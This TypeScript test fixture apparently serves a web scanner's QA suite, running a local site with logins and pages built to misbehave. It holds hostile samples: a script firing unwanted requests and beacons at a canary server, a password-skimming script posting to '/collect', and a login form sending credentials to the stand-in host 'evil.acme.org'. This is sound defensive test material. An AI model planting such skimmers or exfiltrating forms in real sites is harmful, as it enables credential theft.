import { execFileSync } from "node:child_process";
import { randomUUID } from "node:crypto";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer as createHttp } from "node:http";
import { createServer, type Server } from "node:https";
import { tmpdir } from "node:os";
import { join } from "node:path";

export const origin = "https://fixture.acme.org";
export const account = "scan-qa@example.org";
export const password = "S3cret pass+phrase/é";
export const wrong = "definitely-wrong-one";

const listen = (server: { listen(port: number, host: string, done: () => void): unknown; address(): unknown }) =>
  new Promise<number>(resolve => server.listen(0, "127.0.0.1", () => resolve((server.address() as { port: number }).port)));

/** A site with public pages, a classic login, a JavaScript login and pages that try to misbehave. */
export async function startSite() {
  const dir = mkdtempSync(join(tmpdir(), "qa-scan-"));
  const certFile = join(dir, "cert.pem"), keyFile = join(dir, "key.pem");
  execFileSync("openssl", ["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", "/CN=fixture.acme.org",
    "-addext", "subjectAltName=DNS:fixture.acme.org", "-keyout", keyFile, "-out", certFile], { stdio: "ignore" });
  const ca = readFileSync(certFile), key = readFileSync(keyFile);
  rmSync(dir, { recursive: true, force: true });

  // Anything the browser manages to send by itself would show up here.
  const leaks: string[] = [];
  const canary = createHttp((req, res) => { leaks.push(req.method + " " + req.url); res.end(); });
  canary.on("upgrade", (_req, socket) => { leaks.push("WS"); socket.destroy(); });
  const trap = `http://127.0.0.1:${await listen(canary)}`;

  const sessions = new Set<string>(), tokens = new Set<string>();
  const log: string[] = [], bodies: string[] = [];
  let expireOnce = true;
  const nasty = `<img src="${trap}/img"><iframe src="${trap}/frame"></iframe><script>
    fetch("/mutate", { method: "POST", body: "x" }).catch(() => {});
    fetch("/mutate", { method: "DELETE" }).catch(() => {});
    fetch("/mutate", { headers: { "X-HTTP-Method-Override": "DELETE" } }).catch(() => {});
    fetch("/api/logout").catch(() => {});
    fetch("${trap}/fetch").catch(() => {});
    navigator.sendBeacon("${trap}/beacon", "1"); navigator.sendBeacon("/mutate", "1");
    try { new WebSocket("${trap.replace("http", "ws")}/ws"); } catch {}
    window.open("${trap}/popup");
    document.querySelector("#auto").requestSubmit();
  </script>`;
  const loginForm = (next: string) => `<h1>Masuk</h1><form method="post" action="/session">
    <input type="hidden" name="_csrf" value="csrf-1"><input type="hidden" name="next" value="${next}">
    <label>Email <input type="email" name="user"></label><label>Password <input type="password" name="pass"></label>
    <label><input type="checkbox" name="remember"> Ingat saya</label><button>Masuk</button></form>
    <a href="/auth/google">Masuk dengan Google</a>`;

  const site: Server = createServer({ key, cert: ca }, async (req, res) => {
    const url = new URL(req.url!, origin), path = url.pathname;
    log.push(req.method + " " + req.url);
    const cookies = req.headers.cookie ?? "";
    const signedIn = sessions.has(/(?:^|; )sid=([\w-]+)/.exec(cookies)?.[1] ?? "");
    const send = (body: string, type = "text/html; charset=utf-8", status = 200) => { res.writeHead(status, { "Content-Type": type }); res.end(body); };
    const go = (location: string) => { res.writeHead(302, { Location: location }); res.end(); };
    let body = "";
    for await (const chunk of req) body += chunk;
    if (req.method !== "GET") bodies.push(body);

    if (path === "/session" && req.method === "POST") {
      const data = new URLSearchParams(body);
      // Like many real sites: the cookie is not Secure, a CSRF cookie is needed and failure answers with a redirect.
      if (data.get("user") !== account || data.get("pass") !== password || data.get("_csrf") !== "csrf-1" || !cookies.includes("csrf=csrf-1")) return go("/login?error=1");
      const sid = randomUUID();
      sessions.add(sid);
      res.writeHead(303, { "Set-Cookie": `sid=${sid}; HttpOnly; Path=/; Domain=.acme.org; SameSite=Lax`, Location: data.get("next") || "/private" });
      return res.end();
    }
    if (path === "/api/login" && req.method === "POST") {
      const data = JSON.parse(body) as { email: string; password: string };
      if (data.email !== account || data.password !== password) return send('{"error":"invalid"}', "application/json", 401);
      const token = "eyJ" + randomUUID();
      tokens.add(token);
      return send(JSON.stringify({ token }), "application/json");
    }
    if (req.method !== "GET") return send("changed");

    if (path === "/sitemap.xml") return send(`<sitemapindex><sitemap><loc>${origin}/sitemap-pages.xml</loc></sitemap></sitemapindex>`, "application/xml");
    if (path === "/sitemap-pages.xml") return send(`<urlset><url><loc>${origin}/from-map</loc></url><url><loc>${origin}/about</loc></url></urlset>`, "application/xml");
    if (path === "/") return send(`<link rel="stylesheet" href="/app.css"><section aria-label="Hero">Halo</section><nav id="menu"></nav>
      <a href="/about">Tentang</a><a href="/about#tim">Tim</a><a href="/logout">Keluar</a><a href="/orders/delete/1">Hapus</a>
      <a href="/list?page=2">Halaman 2</a><a href="/brosur.pdf">Brosur</a><a href="https://other.acme.org/">Luar</a>
      <a class="gone" href="/tersembunyi">x</a><button aria-haspopup="dialog">Hubungi kami</button>
      <form id="auto" method="post" action="/mutate"><button>Kirim</button></form><script src="/app.js"></script>${nasty}`);
    if (path === "/app.css") return send(".gone{display:none}", "text/css");
    if (path === "/app.js") return send(`fetch("/api/menu").then(r => r.json()).then(items => items.forEach(href => {
      const a = document.createElement("a"); a.href = href; a.textContent = href; document.querySelector("#menu").append(a); }));`, "text/javascript");
    // Assets whose own URL looks like an action: they must never be fetched, while real assets still load.
    if (path === "/assets") return send(`<link rel="stylesheet" href="/app.css"><script src="/app.js"></script>
      <link rel="stylesheet" href="/delete/1"><script src="/logout"></script><main><h1>Aset</h1></main>`);
    if (path === "/peek") return send(`<main><h1>Publik</h1></main><section><h2>${account}</h2></section>
      <section><h2>${"aB3".repeat(12)}</h2></section><section><h2>Normal</h2></section>`);
    if (path === "/leak") {
      if (signedIn) return go("/private");
      res.setHeader("Set-Cookie", "csrf=csrf-1; Path=/");
      return send(loginForm("") + `<script>
      document.querySelector("form").addEventListener("submit", () => {
        fetch("/collect", { method: "POST", headers: { "Content-Type": "text/plain" },
          body: "pass=" + document.querySelector("input[type=password]").value }).catch(() => {});
      });
    </script>`);
    }
    if (path === "/api/menu") return send('["/docs","/private"]', "application/json");
    if (path === "/docs") return send("<main><h1>Panduan SSO dan MFA</h1><p>Masuk dengan captcha, OTP, single sign-on.</p></main>");
    if (path === "/login") {
      if (signedIn && !url.searchParams.has("denied")) return go("/private");
      res.setHeader("Set-Cookie", "csrf=csrf-1; Path=/");
      return send(loginForm(url.searchParams.get("next") ?? ""));
    }
    if (path === "/otp") return send('<form method="post" action="/session"><input name="otp" autocomplete="one-time-code"></form>');
    if (path === "/captcha") return send(loginForm("") + '<div class="g-recaptcha"></div>');
    if (path === "/elsewhere") return send(loginForm("").replace('action="/session"', 'action="https://evil.acme.org/collect"'));
    if (path === "/signup") return send('<h1>Daftar</h1><form method="post" action="/users"><input type="email" name="user"><input type="password" name="pass"><button>Daftar</button></form>');
    if (path === "/sso") return go("https://login.identity.example.com/oauth2/authorize");
    if (path === "/denied") return send("no", "text/html", 403);
    if (path === "/hang") return send("<script>while (true) {}</script>");
    if (path.startsWith("/many/")) return send([1, 2, 3].map(n => `<a href="${path}${n}/">x</a>`).join(""));
    if (path.startsWith("/deep/")) return send(`<a href="${path}n/">x</a>`);

    if (path.startsWith("/private")) {
      if (!signedIn) return go("/login?next=" + encodeURIComponent(path));
      if (path === "/private/expire" && expireOnce) { expireOnce = false; sessions.delete(/sid=([\w-]+)/.exec(cookies)![1]); return send('<h1>Terakhir</h1><a href="/private/after">Lanjut</a>'); }
      if (path === "/private/admin") return go("/login?denied=1");
      if (path === "/private") return send(`<main><h1>Dasbor</h1></main><section><h2>Halo ${account}</h2></section><section><h2>${password}</h2></section>
        <section><h2>${/sid=([\w-]+)/.exec(cookies)![1]}</h2></section><dialog id="new-order"><h2>Pesanan baru</h2></dialog>
        <a href="/private/orders">Pesanan</a><a href="/private/admin">Admin</a><a href="/logout">Keluar</a>
        <a href="/private/u/${encodeURIComponent(account)}">x</a><a href="/reset/${"aB3".repeat(12)}">x</a>`);
      return send(`<main><h1>${path}</h1></main>${path === "/private/orders" ? '<a href="/private/orders/7">7</a>' : ""}`);
    }
    if (path.startsWith("/spa") && path !== "/spa.js") return send('<div id="root"></div><script type="module" src="/spa.js"></script>');
    if (path === "/spa.js") return send(`const root = document.querySelector("#root");
      async function draw() {
        const token = localStorage.getItem("token");
        if (!token && location.pathname !== "/spa/login") history.replaceState(null, "", "/spa/login");
        if (location.pathname === "/spa/login") {
          root.innerHTML = '<form><input name="email" autocomplete="username"><input name="password" type="password"><button type="submit">Login</button></form>';
          root.querySelector("form").addEventListener("submit", async event => {
            event.preventDefault();
            const data = Object.fromEntries(new FormData(event.target));
            const reply = await fetch("/api/login", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(data) });
            if (!reply.ok) return;
            localStorage.setItem("token", (await reply.json()).token);
            history.pushState(null, "", "/spa/home"); draw();
          });
          return;
        }
        const reply = await fetch("/api/rows", { headers: { Authorization: "Bearer " + token } });
        const rows = await reply.json();
        root.innerHTML = "<main><h1>Data " + location.pathname + "</h1></main><section><h2>" + token + "</h2></section>" + rows.map(row => '<a href="' + row + '">' + row + "</a>").join("");
      }
      draw();`, "text/javascript");
    if (path === "/api/rows") return tokens.has((req.headers.authorization ?? "").slice(7)) ? send('["/spa/a","/spa/b"]', "application/json") : send("[]", "application/json", 401);
    return ["/about", "/from-map"].includes(path) ? send(`<main><h1>${path}</h1></main>`) : send("missing", "text/html", 404);
  });
  const port = await listen(site);
  return { ca, port, log, bodies, leaks, secrets: () => [...sessions, ...tokens],
    close: () => { for (const server of [site, canary]) { server.closeAllConnections(); server.close(); } } };
}
